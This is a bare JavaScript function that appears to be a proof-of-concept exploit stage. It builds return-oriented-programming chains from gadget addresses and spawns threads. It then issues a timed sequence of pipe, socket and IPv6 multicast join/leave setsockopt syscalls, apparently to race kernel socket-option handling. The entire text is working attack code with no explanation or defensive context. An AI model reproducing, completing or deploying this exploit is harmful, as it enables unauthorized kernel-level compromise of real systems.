function poc_run(){
  const b=Number(native_context.targets.errno_fn)-OFFSETS.lk_errno,t=native_context.targets,w=(a,v)=>write64(a,v);
  const m=(n)=>{const p=malloc(n);for(let i=0;i<n;i++)write8(p+i,0);return p;};
  const pfd=m(8),src=m(16),rbuf=m(0x100),tls=m(0x40),ts=m(0x10);
  write8(src,0x41);w(ts,0);w(ts+8,50000000);
  const p1=m(0x68),s1=m(0x800),c1=m(8),d1=m(8),p2=m(0x68),s2=m(0x800),c2=m(8),d2=m(8);
  const H1=s1+0x400,H2=s2+0x400;
  const chain=(H,n,f,l,o,v,len)=>{let i=0;const e=(x)=>{w(H+i*8,x);i++;};const pr=(g,x)=>{e(g);e(x);};
    pr(t.pop_rax,n);pr(t.pop_rdi,f);pr(t.pop_rsi,l);pr(t.pop_rdx,o);pr(t.pop_rcx,v);pr(t.pop_r8,len);pr(t.pop_r9,0);e(t.syscall_wrapper);e(t.pop_rsp);e(H);};
  chain(H1,4,6,src,1,0,0);
  const par=(p,s,c,d)=>{for(let i=0;i<0x68;i++)write8(p+i,0);w(p,t.pop_rax);w(p+0x10,s);w(p+0x18,0x400);w(p+0x20,tls);w(p+0x30,c);w(p+0x38,d);};
  par(p1,s1,c1,d1);par(p2,s2,c2,d2);
  const rq=m(20);w(rq,0x2ff);w(rq+12,0xadde0000);w(rq+16,1);
  const mf=m(0x118);w(mf,1);w(mf+4,1);w(mf+8,1);w(mf+0x10,0x1c1c);w(mf+0x18,0x2ff);w(mf+0x24,0xadde0000);
  const sc=mf+0x98;w(mf+0x90,sc);w(sc,0x1c1c);w(sc+8,0xb80d0120);w(sc+0x14,0x01000000);
  chain(H2,0x69,7,41,74,mf,0x98);
  globalThis.PROBE_OUTPUTS=[{tag:'pfd',addr:pfd,length:8},{tag:'ctid1',addr:c1,length:8},{tag:'ptid1',addr:d1,length:8},{tag:'ctid2',addr:c2,length:8},{tag:'ptid2',addr:d2,length:8},{tag:'rbuf',addr:rbuf,length:8}];
  return [
    {rax:SYSCALL.pipe,address:t.syscall_wrapper,args:[pfd,0,0,0,0,0],tag:'pipe'},
    {rax:SYSCALL.write,address:t.syscall_wrapper,args:[6,src,1,0,0,0],tag:'seed'},
    {address:b+0x1d470,args:[p1,0x68],tag:'t1'},
    {rax:SYSCALL.nanosleep,address:t.syscall_wrapper,args:[ts,0,0,0,0,0],tag:'s50'},
    {rax:SYSCALL.read,address:t.syscall_wrapper,args:[5,rbuf,0x100,0,0,0],tag:'rd'},
    {rax:SYSCALL.socket,address:t.syscall_wrapper,args:[28,2,0,0,0,0],tag:'sk'},
    {rax:SYSCALL.setsockopt,address:t.syscall_wrapper,args:[7,41,12,rq,20,0],tag:'join'},
    {address:b+0x1d470,args:[p2,0x68],tag:'t2'},
    {rax:SYSCALL.nanosleep,address:t.syscall_wrapper,args:[ts,0,0,0,0,0],tag:'s50b'},
    {rax:SYSCALL.setsockopt,address:t.syscall_wrapper,args:[7,41,13,rq,20,0],tag:'leave'},
    {rax:SYSCALL.nanosleep,address:t.syscall_wrapper,args:[ts,0,0,0,0,0],tag:'sp'},
    {address:native_context.targets.errno_fn,args:[],tag:'errno'}
  ];
}
